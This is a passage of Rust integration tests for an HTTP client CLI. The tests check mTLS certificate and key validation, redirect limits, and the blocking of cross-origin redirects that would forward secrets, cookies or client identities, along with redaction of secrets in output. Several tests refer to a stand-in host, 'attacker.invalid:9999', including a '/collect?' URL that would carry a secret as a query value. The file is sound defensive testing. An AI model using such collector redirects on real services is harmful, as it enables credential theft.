    assert_eq!(doc["results"][0]["status"], Value::Null);
    assert!(doc["results"][0]["error"].is_string(), "{doc}");
}

#[test]
fn mtls_client_identity_validation_and_replay_skip_loading() {
    let dir = TestDir::new("mtls-validation");
    let server = TestServer::start();
    let mtls = TlsServer::start_mtls();
    dir.write(
        "plain.http",
        &format!("# @assert status == 200\nGET {}/secure\n", server.base()),
    );
    dir.write("client.pem", mtls.client_cert_pem());
    dir.write("client.key", mtls.client_key_pem());
    dir.write("empty.pem", "");
    dir.write("bad-cert.pem", "not a certificate\n");
    dir.write("bad-key.pem", "not a key\n");
    dir.write(
        "garbage-key.pem",
        "-----BEGIN PRIVATE KEY-----\nnotbase64\n-----END PRIVATE KEY-----\n",
    );
    let mismatch_key_pem = KeyPair::generate().unwrap().serialize_pem();
    dir.write("mismatch.key", &mismatch_key_pem);
    dir.write(
        "cfg/single-cert.toml",
        "[defaults]\nclient_cert = \"client.pem\"\n",
    );
    dir.write(
        "cfg/single-key.toml",
        "[defaults]\nclient_key = \"client.key\"\n",
    );
    dir.write(
        "cfg/cli-single.toml",
        "[defaults]\nclient_key = \"client.key\"\n",
    );

    let sensitive = [
        mtls.client_key_pem().lines().nth(1).unwrap().to_string(),
        mismatch_key_pem.lines().nth(1).unwrap().to_string(),
    ];
    let assert_no_key_leak = |out: &Output| {
        let combined = format!("{}{}", stdout(out), stderr(out));
        for part in &sensitive {
            assert!(!combined.contains(part), "key material leaked: {combined}");
        }
    };

    let out = suzi(
        dir.path(),
        &["run", "plain.http", "--client-cert", "client.pem"],
    );
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(stdout(&out).is_empty());
    assert!(
        stderr(&out).contains("--client-cert and --client-key must be provided together"),
        "{}",
        stderr(&out)
    );
    assert!(stderr(&out).contains("client.pem"), "{}", stderr(&out));
    assert_eq!(server.request_count(), 0);

    let out = suzi(
        dir.path(),
        &["run", "plain.http", "--client-key", "client.key"],
    );
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(
        stderr(&out).contains("--client-cert and --client-key must be provided together"),
        "{}",
        stderr(&out)
    );
    assert!(stderr(&out).contains("client.key"), "{}", stderr(&out));
    assert_eq!(server.request_count(), 0);

    let out = suzi(
        dir.path(),
        &[
            "run",
            "plain.http",
            "--config",
            "cfg/cli-single.toml",
            "--client-cert",
            "client.pem",
        ],
    );
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(
        stderr(&out).contains("--client-cert and --client-key must be provided together"),
        "{}",
        stderr(&out)
    );
    assert!(stderr(&out).contains("client.pem"), "{}", stderr(&out));
    assert_eq!(server.request_count(), 0);

    for cfg in ["cfg/single-cert.toml", "cfg/single-key.toml"] {
        let out = suzi(dir.path(), &["run", "plain.http", "--config", cfg]);
        assert_eq!(out.status.code(), Some(2), "cfg {cfg}: {}", stderr(&out));
        assert!(stdout(&out).is_empty());
        assert!(
            stderr(&out).contains("client_cert and client_key must be set together"),
            "cfg {cfg}: {}",
            stderr(&out)
        );
        let needle = if cfg.ends_with("single-cert.toml") {
            "client.pem"
        } else {
            "client.key"
        };
        assert!(stderr(&out).contains(needle), "cfg {cfg}: {}", stderr(&out));
        assert_eq!(server.request_count(), 0);
        assert_no_key_leak(&out);
    }

    let cases: Vec<(Vec<&str>, &str, &str)> = vec![
        (
            vec!["--client-cert", "missing.pem", "--client-key", "client.key"],
            "failed to read client certificate",
            "missing.pem",
        ),
        (
            vec!["--client-cert", "client.pem", "--client-key", "missing.key"],
            "failed to read client private key",
            "missing.key",
        ),
        (
            vec!["--client-cert", "empty.pem", "--client-key", "client.key"],
            "invalid client certificate",
            "empty.pem",
        ),
        (
            vec!["--client-cert", "client.pem", "--client-key", "empty.pem"],
            "invalid client private key",
            "empty.pem",
        ),
        (
            vec![
                "--client-cert",
                "bad-cert.pem",
                "--client-key",
                "client.key",
            ],
            "invalid client certificate",
            "bad-cert.pem",
        ),
        (
            vec!["--client-cert", "client.pem", "--client-key", "bad-key.pem"],
            "invalid client private key",
            "bad-key.pem",
        ),
        (
            vec![
                "--client-cert",
                "client.pem",
                "--client-key",
                "garbage-key.pem",
            ],
            "invalid client certificate/key identity",
            "garbage-key.pem",
        ),
        (
            vec![
                "--client-cert",
                "client.pem",
                "--client-key",
                "mismatch.key",
            ],
            "invalid client certificate/key identity",
            "mismatch.key",
        ),
    ];
    for (flags, expected, needle) in &cases {
        for dry_run in [false, true] {
            let mut args = vec!["run", "plain.http"];
            if dry_run {
                args.push("--dry-run");
            }
            args.extend(flags.iter().copied());
            let out = suzi(dir.path(), &args);
            assert_eq!(
                out.status.code(),
                Some(2),
                "flags {flags:?} dry_run={dry_run}: stdout {}, stderr {}",
                stdout(&out),
                stderr(&out)
            );
            assert!(stdout(&out).is_empty(), "flags {flags:?}");
            let err = stderr(&out);
            assert!(err.contains(expected), "flags {flags:?}: {err}");
            assert!(err.contains(needle), "flags {flags:?}: {err}");
            assert_eq!(server.request_count(), 0, "flags {flags:?}");
            assert_no_key_leak(&out);
        }
    }

    let out = suzi(
        dir.path(),
        &[
            "run",
            "plain.http",
            "--dry-run",
            "--client-cert",
            "client.pem",
            "--client-key",
            "client.key",
        ],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    assert_no_key_leak(&out);
    assert_eq!(server.request_count(), 0);

    let out = suzi(dir.path(), &["run", "plain.http", "--record", "fixtures"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let requests_before_replay = server.request_count();
    assert_eq!(requests_before_replay, 1);

    let out = suzi(
        dir.path(),
        &[
            "run",
            "plain.http",
            "--replay",
            "fixtures",
            "--cacert",
            "missing-ca.pem",
            "--client-cert",
            "missing.pem",
            "--client-key",
            "missing.key",
            "--json",
        ],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    assert_eq!(json(&out)["results"][0]["status"], 200);
    assert_eq!(server.request_count(), requests_before_replay);

    let out = suzi(
        dir.path(),
        &[
            "run",
            "plain.http",
            "--replay",
            "fixtures",
            "--client-cert",
            "client.pem",
        ],
    );
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(
        stderr(&out).contains("--client-cert and --client-key must be provided together"),
        "{}",
        stderr(&out)
    );
    assert_eq!(server.request_count(), requests_before_replay);

    for cfg in ["cfg/single-cert.toml", "cfg/single-key.toml"] {
        let out = suzi(
            dir.path(),
            &["run", "plain.http", "--replay", "fixtures", "--config", cfg],
        );
        assert_eq!(out.status.code(), Some(2), "cfg {cfg}: {}", stderr(&out));
        assert!(
            stderr(&out).contains("client_cert and client_key must be set together"),
            "cfg {cfg}: {}",
            stderr(&out)
        );
        assert_eq!(server.request_count(), requests_before_replay);
    }
}

#[test]
fn redirect_directives_control_redirect_limit() {
    let dir = TestDir::new("redirects");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "redirects.http",
        &format!(
            "\
# @name zero
# @redirects 0
# @assert status == 302
GET {base}/redirect/1

###
# @name one
# @redirects 1
# @assert status == 200
GET {base}/redirect/1

###
# @name default-ten
# @assert status == 200
GET {base}/redirect/10

###
# @name raised
# @redirects 11
# @assert status == 200
GET {base}/redirect/11
"
        ),
    );

    let out = suzi(dir.path(), &["run", "redirects.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let results = doc["results"].as_array().unwrap();
    assert_eq!(results.len(), 4, "{doc}");
    assert_eq!(results[0]["name"], "zero");
    assert_eq!(results[0]["status"], 302, "{doc}");
    assert_eq!(
        results[0]["response"]["headers"]["location"], "/redirect/0",
        "{doc}"
    );
    assert_eq!(results[1]["name"], "one");
    assert_eq!(results[1]["status"], 200, "{doc}");
    assert_eq!(results[2]["name"], "default-ten");
    assert_eq!(results[2]["status"], 200, "{doc}");
    assert_eq!(results[3]["name"], "raised");
    assert_eq!(results[3]["status"], 200, "{doc}");
    assert_eq!(server.request_count(), 1 + 2 + 11 + 12);

    let before = server.request_count();
    dir.write(
        "over-limit.http",
        &format!("# @assert status == 200\nGET {base}/redirect/11\n"),
    );
    let out = suzi(dir.path(), &["run", "over-limit.http", "--json"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], Value::Null, "{doc}");
    assert!(doc["results"][0]["error"].is_string(), "{doc}");
    assert_eq!(server.request_count(), before + 11);
}

#[test]
fn oauth_token_redirects_use_default_policy_while_target_uses_directive() {
    let dir = TestDir::new("redirects-oauth");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "oauth.http",
        &format!(
            "\
# @oauth client_credentials {base}/oauth/token/redirect client_id=id client_secret=sec
# @redirects 0
# @assert status == 302
GET {base}/redirect/1
"
        ),
    );
    let out = suzi(dir.path(), &["run", "oauth.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 302, "{doc}");
    let targets: Vec<String> = server
        .requests()
        .into_iter()
        .map(|request| request.target)
        .collect();
    assert_eq!(
        targets,
        vec!["/oauth/token/redirect", "/oauth/token", "/redirect/1"]
    );
}

#[test]
fn sensitive_redirects_block_cross_origin_for_all_redirect_statuses_and_payload_locations() {
    let dir = TestDir::new("sensitive-redirects");
    let server = TestServer::start();
    let base = server.base();
    let secret = "sensitive-redirect-secret-71";
    dir.write(
        ".suzi/secrets.local.toml",
        &format!("[secrets]\napi = \"{secret}\"\n"),
    );

    let mut source = String::new();
    let mut expected = Vec::new();
    let body = "{\"token\":\"{{secret:api}}\"}";
    for status in [301, 302, 303, 307, 308] {
        source.push_str(&format!(
            "# @name url-{status}\nGET {base}/redirect-external/{status}?token={{{{secret:api}}}}\n\n###\n"
        ));
        expected.push(status);
        source.push_str(&format!(
            "# @name header-{status}\nGET {base}/redirect-external/{status}\nX-Api-Key: {{{{secret:api}}}}\n\n###\n"
        ));
        expected.push(status);
        source.push_str(&format!(
            "# @name body-{status}\nPOST {base}/redirect-external/{status}\nContent-Type: application/json\n\n{body}\n\n###\n"
        ));
        expected.push(status);
    }
    dir.write("sensitive.http", &source);
    let out = suzi(dir.path(), &["run", "sensitive.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let results = doc["results"].as_array().unwrap();
    assert_eq!(results.len(), expected.len(), "{doc}");
    for (result, status) in results.iter().zip(expected.iter().copied()) {
        assert_eq!(result["status"], status, "{result}");
        let error = result["error"]
            .as_str()
            .unwrap_or_else(|| panic!("{result}"));
        assert!(error.contains("blocked redirect"), "{error}");
        assert!(error.contains("attacker.invalid:9999"), "{error}");
        assert!(
            error.contains("sensitive values or transport credentials"),
            "{error}"
        );
        assert!(!error.contains("redirect-query-secret-71"), "{error}");
    }
    assert!(!stdout(&out).contains(secret), "{}", stdout(&out));
    assert!(
        !stdout(&out).contains("redirect-query-secret-71"),
        "{}",
        stdout(&out)
    );
    assert_eq!(server.request_count(), expected.len());
}

#[test]
fn stored_session_cookies_protect_cross_origin_redirects() {
    let dir = TestDir::new("stored-cookie-redirect");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "cookie-redirect.http",
        &format!(
            "\
# @name login
POST {base}/session-login
Content-Type: application/json

{{}}
###
# @name protected-redirect
GET {base}/redirect-external/302
"
        ),
    );

    let out = suzi(dir.path(), &["run", "cookie-redirect.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 200, "{doc}");
    assert_eq!(doc["results"][1]["status"], 302, "{doc}");
    let error = doc["results"][1]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{doc}");
    assert!(error.contains("attacker.invalid:9999"), "{doc}");
    assert!(
        !stdout(&out).contains("cookie-secret-5a7c"),
        "{}",
        stdout(&out)
    );

    let requests = server.requests();
    assert_eq!(requests.len(), 2);
    assert_eq!(
        requests[1].headers.get("cookie").map(String::as_str),
        Some("sid=cookie-secret-5a7c")
    );
}

#[test]
fn configured_client_identity_protects_cross_origin_redirects() {
    let dir = TestDir::new("mtls-cross-origin-redirect");
    let server = TlsServer::start_mtls();
    dir.write("ca.pem", &server.ca_pem);
    dir.write("client.pem", server.client_cert_pem());
    dir.write("client.key", server.client_key_pem());
    dir.write(
        "client-identity-redirect.http",
        &format!("GET https://{}/redirect-external/302\n", server.addr),
    );

    let out = suzi(
        dir.path(),
        &[
            "run",
            "client-identity-redirect.http",
            "--cacert",
            "ca.pem",
            "--client-cert",
            "client.pem",
            "--client-key",
            "client.key",
            "--json",
        ],
    );
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{doc}");
    assert!(error.contains("attacker.invalid:9999"), "{doc}");
    assert_eq!(
        server.request_count(),
        1,
        "the protected request should reach the mTLS server once"
    );
}

#[test]
fn newly_set_cookies_protect_cross_origin_redirects() {
    let dir = TestDir::new("fresh-cookie-redirect");
    let source = TestServer::start();
    let attacker = TestServer::start();
    dir.write(
        "fresh-cookie-redirect.http",
        &format!(
            "GET {}/redirect-set-cookie?port={}\n",
            source.base(),
            attacker.addr.port()
        ),
    );

    let out = suzi(dir.path(), &["run", "fresh-cookie-redirect.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 302, "{doc}");
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{doc}");
    assert!(
        error.contains(&format!("127.0.0.1:{}", attacker.addr.port())),
        "{doc}"
    );
    assert!(
        !stdout(&out).contains("fresh-cookie-secret-91bd"),
        "{}",
        stdout(&out)
    );
    assert_eq!(source.request_count(), 1);
    assert_eq!(
        attacker.request_count(),
        0,
        "the fresh cookie must not be sent cross-origin"
    );
}

#[test]
fn sensitive_zero_redirect_limit_returns_the_original_response() {
    let dir = TestDir::new("sensitive-zero-redirect-limit");
    let server = TestServer::start();
    let base = server.base();
    let secret = "redirect-zero-secret-31af";
    dir.write(
        ".suzi/secrets.local.toml",
        &format!("[secrets]\napi = \"{secret}\"\n"),
    );
    dir.write(
        "zero.http",
        &format!("# @redirects 0\nGET {base}/redirect-external/302?token={{{{secret:api}}}}\n"),
    );

    let out = suzi(dir.path(), &["run", "zero.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 302, "{doc}");
    assert!(doc["results"][0]["error"].is_null(), "{doc}");
    assert_eq!(
        doc["results"][0]["response"]["headers"]["location"],
        "http://attacker.invalid:9999/collect?redirect-query-secret-71",
        "{doc}"
    );
    assert!(!stdout(&out).contains(secret), "{}", stdout(&out));
    assert_eq!(
        server.request_count(),
        1,
        "zero redirects must not follow Location"
    );
}

#[test]
fn sensitive_same_origin_redirects_still_work_without_referer() {
    let dir = TestDir::new("sensitive-same-origin-redirect");
    let server = TestServer::start();
    let base = server.base();
    let secret = "same-origin-secret-71";
    dir.write(
        ".suzi/secrets.local.toml",
        &format!("[secrets]\napi = \"{secret}\"\n"),
    );
    dir.write(
        "same-origin.http",
        &format!("# @redirects 1\nGET {base}/redirect/1?token={{{{secret:api}}}}\nX-Api-Key: {{{{secret:api}}}}\n"),
    );
    let out = suzi(dir.path(), &["run", "same-origin.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 200, "{doc}");
    let requests = server.requests();
    assert_eq!(requests.len(), 2);
    assert_eq!(
        requests[1].headers.get("x-api-key").map(String::as_str),
        Some(secret)
    );
    assert!(
        !requests[1].headers.contains_key("referer"),
        "{:?}",
        requests[1].headers
    );
}

#[test]
fn oauth_token_requests_use_sensitive_redirect_policy() {
    let dir = TestDir::new("oauth-sensitive-redirect");
    let server = TestServer::start();
    let base = server.base();
    let secret = "oauth-redirect-secret-71";
    dir.write(
        ".suzi/secrets.local.toml",
        &format!("[secrets]\napi = \"{secret}\"\n"),
    );
    dir.write(
        "oauth-redirect.http",
        &format!(
            "# @oauth client_credentials {base}/redirect-external/302 client_id=id client_secret={{{{secret:api}}}}\nGET {base}/me\n"
        ),
    );
    let out = suzi(dir.path(), &["run", "oauth-redirect.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{doc}");
    assert!(error.contains("attacker.invalid:9999"), "{doc}");
    assert!(!error.contains("redirect-query-secret-71"), "{doc}");
    assert!(!stdout(&out).contains(secret), "{}", stdout(&out));
    assert_eq!(
        server.request_count(),
        1,
        "the protected target request must not be sent"
    );
}

#[test]
fn oauth_redirect_cookie_values_are_redacted_from_blocked_origin() {
    let dir = TestDir::new("oauth-redirect-cookie-redaction");
    let server = TestServer::start();
    let base = server.base();
    let cookie_secret = "oauth-cookie-secret-9f3a8c17d2e5b4";
    dir.write(
        "oauth-redirect-cookie.http",
        &format!(
            "# @oauth client_credentials {base}/oauth/token/redirect-cookie client_id=id client_secret=client-secret\nGET {base}/me\n"
        ),
    );

    let out = suzi(dir.path(), &["run", "oauth-redirect-cookie.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{doc}");
    assert!(error.contains("attacker.invalid:9999"), "{doc}");
    assert!(!error.contains(cookie_secret), "{error}");
    assert!(!stdout(&out).contains(cookie_secret), "{}", stdout(&out));
    assert!(!stderr(&out).contains(cookie_secret), "{}", stderr(&out));
    assert_eq!(
        server.request_count(),
        1,
        "the protected target request must not be sent"
    );
}

#[test]
fn literal_credentials_block_cross_origin_redirects() {
    let dir = TestDir::new("literal-credential-redirect");
    let server = TestServer::start();
    let base = server.base();
    let query_value = "literal-query-secret-71";
    let header_value = "literal-header-secret-72";
    let body_value = "literal-body-secret-73";
    let file_var_value = "plain-file-var-secret-74";
    dir.write(
        "literal.http",
        &format!(
            "\
@token = {file_var_value}
# @name query
GET {base}/redirect-external/302?token={query_value}

###
# @name header
GET {base}/redirect-external/302
X-Api-Key: {header_value}

###
# @name body
POST {base}/redirect-external/302
Content-Type: application/json

{{\"password\":\"{body_value}\"}}

###
# @name plain-var
GET {base}/redirect-external/302?token={{{{token}}}}

###
# @name ndjson
POST {base}/redirect-external/302
Content-Type: application/x-ndjson

{{\"oauth2_token\":\"literal-ndjson-secret-75\"}}
{{\"x\":1}}

###
# @name bearer-body
POST {base}/redirect-external/302
Content-Type: application/json

{{\"note\":\"Bearer raw-redirect-bearer-75\"}}

###
# @name bearer-header
GET {base}/redirect-external/302
X-Trace: Bearer raw-redirect-bearer-76

###
# @name session-query
GET {base}/redirect-external/302?session_id=literal-session-secret-91
"
        ),
    );
    let out = suzi(dir.path(), &["run", "literal.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let results = doc["results"].as_array().unwrap();
    assert_eq!(results.len(), 8, "{doc}");
    for result in results {
        assert_eq!(result["status"], 302, "{result}");
        let error = result["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{error}");
        assert!(error.contains("attacker.invalid:9999"), "{error}");
        assert!(!error.contains("redirect-query-secret-71"), "{error}");
    }
    let session_query = results
        .iter()
        .find(|result| result["name"] == "session-query")
        .unwrap();
    assert!(
        session_query["url"]
            .as_str()
            .unwrap()
            .contains("session_id=***"),
        "{session_query}"
    );
    assert!(
        !stdout(&out).contains("literal-session-secret-91"),
        "{}",
        stdout(&out)
    );
    assert_eq!(server.request_count(), 8);
}

#[test]
fn literal_body_credentials_are_redacted_from_blocked_redirect_errors() {
    let dir = TestDir::new("literal-body-redirect-redaction");
    let server = TestServer::start();
    let base = server.base();
    let secret = "LowerCase-Body-Secret-91aF";
    let lower = "lowercase-body-secret-91af";
    dir.write(
        "body.http",
        &format!(
            "POST {base}/redirect-external-lowerbody/302\nContent-Type: application/json\n\n{{\"password\":\"{secret}\"}}\n"
        ),
    );
    let out = suzi(dir.path(), &["run", "body.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{doc}");
    assert!(error.contains("attacker.invalid:9999"), "{doc}");
    for needle in [secret, lower] {
        assert!(!error.contains(needle), "{error}");
        assert!(!stdout(&out).contains(needle), "{}", stdout(&out));
        assert!(!stderr(&out).contains(needle), "{}", stderr(&out));
    }
    assert_eq!(server.request_count(), 1);
}

#[test]
fn sensitive_redirects_follow_same_origin_before_blocking_cross_origin() {
    let dir = TestDir::new("redirect-chain-cross-origin");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "chain.http",
        &format!("GET {base}/redirect-via-same-origin\nX-Api-Key: same-origin-chain-secret-75\n"),
    );
    let out = suzi(dir.path(), &["run", "chain.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 302, "{doc}");
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(error.contains("attacker.invalid:9999"), "{error}");
    let targets: Vec<String> = server
        .requests()
        .into_iter()
        .map(|request| request.target)
        .collect();
    assert_eq!(
        targets,
        vec!["/redirect-via-same-origin", "/redirect-external/302"]
    );
}

#[test]
fn ordinary_cross_origin_redirects_still_work() {
    let dir = TestDir::new("ordinary-cross-origin-redirect");
    let source = TestServer::start();
    let target = TestServer::start();
    dir.write(
        "ordinary.http",
        &format!(
            "# @assert status == 200\nGET {}/redirect-to-port?port={}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi(dir.path(), &["run", "ordinary.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 200, "{doc}");
    assert_eq!(source.request_count(), 1);
    assert_eq!(target.request_count(), 1);
    assert_eq!(
        target.requests()[0]
            .headers
            .get("cookie")
            .map(String::as_str),
        None
    );
}

#[test]
fn unrelated_path_cookies_do_not_block_cross_origin_redirects() {
    let dir = TestDir::new("unrelated-cookie-path-redirect");
    let source = TestServer::start();
    let target = TestServer::start();
    let cookie_secret = "cookie-path-secret-83";
    dir.write(
        "cookie.http",
        &format!(
            "# @assert status == 200\nGET {}/redirect-set-unrelated-cookie?port={}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi(dir.path(), &["run", "cookie.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 200, "{doc}");
    assert_eq!(source.request_count(), 1);
    assert_eq!(target.request_count(), 1);
    assert_eq!(
        target.requests()[0]
            .headers
            .get("cookie")
            .map(String::as_str),
        None
    );
    assert!(!stdout(&out).contains(cookie_secret), "{}", stdout(&out));
}

#[test]
fn non_followed_redirect_statuses_are_not_blocked() {
    let dir = TestDir::new("non-followed-redirect-statuses");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "statuses.http",
        &format!(
            "\
# @assert status == 300
GET {base}/redirect-external/300
X-Api-Key: non-followed-secret-76

###
# @assert status == 304
GET {base}/redirect-external/304
X-Api-Key: non-followed-secret-76
"
        ),
    );
    let out = suzi(dir.path(), &["run", "statuses.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 300, "{doc}");
    assert!(doc["results"][0]["error"].is_null(), "{doc}");
    assert_eq!(doc["results"][1]["status"], 304, "{doc}");
    assert!(doc["results"][1]["error"].is_null(), "{doc}");
    assert_eq!(server.request_count(), 2);
}

#[test]
fn poll_does_not_retry_blocked_redirects() {
    let dir = TestDir::new("poll-blocked-redirect");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "poll.http",
        &format!(
            "\
# @poll 3 interval=50ms
# @assert status == 200
GET {base}/redirect-external/302
X-Api-Key: poll-blocked-secret-77
"
        ),
    );
    let out = suzi(dir.path(), &["run", "poll.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 302, "{doc}");
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert_eq!(
        server.request_count(),
        1,
        "@poll must not retry a deterministic blocked redirect"
    );
}

#[test]
fn many_redirect_limits_work_with_lazy_client_cache() {
    let dir = TestDir::new("many-redirect-limits");
    let server = TestServer::start();
    let base = server.base();
    let mut source = String::new();
    for limit in 0..=5 {
        source.push_str(&format!(
            "# @redirects {limit}\n# @assert status == 200\nGET {base}/redirect/0\n\n###\n"
        ));
    }
    dir.write("limits.http", &source);
    let out = suzi(dir.path(), &["run", "limits.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let results = doc["results"].as_array().unwrap();
    assert_eq!(results.len(), 6, "{doc}");
    assert!(
        results.iter().all(|result| result["status"] == 200),
        "{doc}"
    );
}

#[test]
fn oauth_blocked_redirect_redacts_intermediate_hop_and_lowercased_cookies() {
    for (path, cookie_value, cookie_lower, hops) in [
        (
            "/oauth/token/redirect-cookie-hop",
            "HopCookieSecretHop9f3a",
            "hopcookiesecrethop9f3a",
            2,
        ),
        (
            "/oauth/token/redirect-cookie-mixed",
            "OAuthCookieSecretMix9f3a",
            "oauthcookiesecretmix9f3a",
            1,
        ),
    ] {
        let dir = TestDir::new("oauth-redirect-cookie-redaction");
        let server = TestServer::start();
        let base = server.base();
        dir.write(
            "oauth-redirect-cookie.http",
            &format!(
                "# @oauth client_credentials {base}{path} client_id=id client_secret=client-secret\nGET {base}/me\n"
            ),
        );

        let out = suzi(dir.path(), &["run", "oauth-redirect-cookie.http", "--json"]);
        assert_eq!(
            out.status.code(),
            Some(1),
            "stdout: {}, stderr: {}",
            stdout(&out),
            stderr(&out)
        );
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{doc}");
        assert!(error.contains("attacker.invalid:9999"), "{doc}");
        for needle in [cookie_value, cookie_lower] {
            assert!(!error.contains(needle), "{error}");
            assert!(!stdout(&out).contains(needle), "{}", stdout(&out));
            assert!(!stderr(&out).contains(needle), "{}", stderr(&out));
        }
        assert_eq!(server.request_count(), hops);
    }
}

#[test]
fn literal_header_and_form_credentials_are_redacted_from_blocked_redirect_errors() {
    for (file, source, secret, lower) in [
        (
            "header.http",
            "GET {base}/redirect-external-lowerheader/302?x={{secret:api}}\nX-Password: LowerCase-Header-Secret-91aF\n",
            "LowerCase-Header-Secret-91aF",
            "lowercase-header-secret-91af",
        ),
        (
            "form.http",
            "POST {base}/redirect-external-lowerform/302\nContent-Type: application/x-www-form-urlencoded\n\nsession_id=LowerCase-Form-Secret-91aF\n",
            "LowerCase-Form-Secret-91aF",
            "lowercase-form-secret-91af",
        ),
    ] {
        let dir = TestDir::new("literal-header-form-redirect-redaction");
        dir.write(
            ".suzi/secrets.local.toml",
            "[secrets]\napi = \"url-secret-77\"\n",
        );
        let server = TestServer::start();
        let base = server.base();
        dir.write(file, &source.replace("{base}", &base));
        let out = suzi(dir.path(), &["run", file, "--json"]);
        assert_eq!(
            out.status.code(),
            Some(1),
            "stdout: {}, stderr: {}",
            stdout(&out),
            stderr(&out)
        );
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{doc}");
        assert!(error.contains("attacker.invalid:9999"), "{doc}");
        for needle in [secret, lower] {
            assert!(!error.contains(needle), "{error}");
            assert!(!stdout(&out).contains(needle), "{}", stdout(&out));
            assert!(!stderr(&out).contains(needle), "{}", stderr(&out));
        }
        assert_eq!(server.request_count(), 1);
    }
}

#[test]
fn file_bodies_block_cross_origin_redirects() {
    let dir = TestDir::new("file-body-redirects");
    let server = TestServer::start();
    let base = server.base();
    let file_body_secret = "file-body-redirect-secret-81";
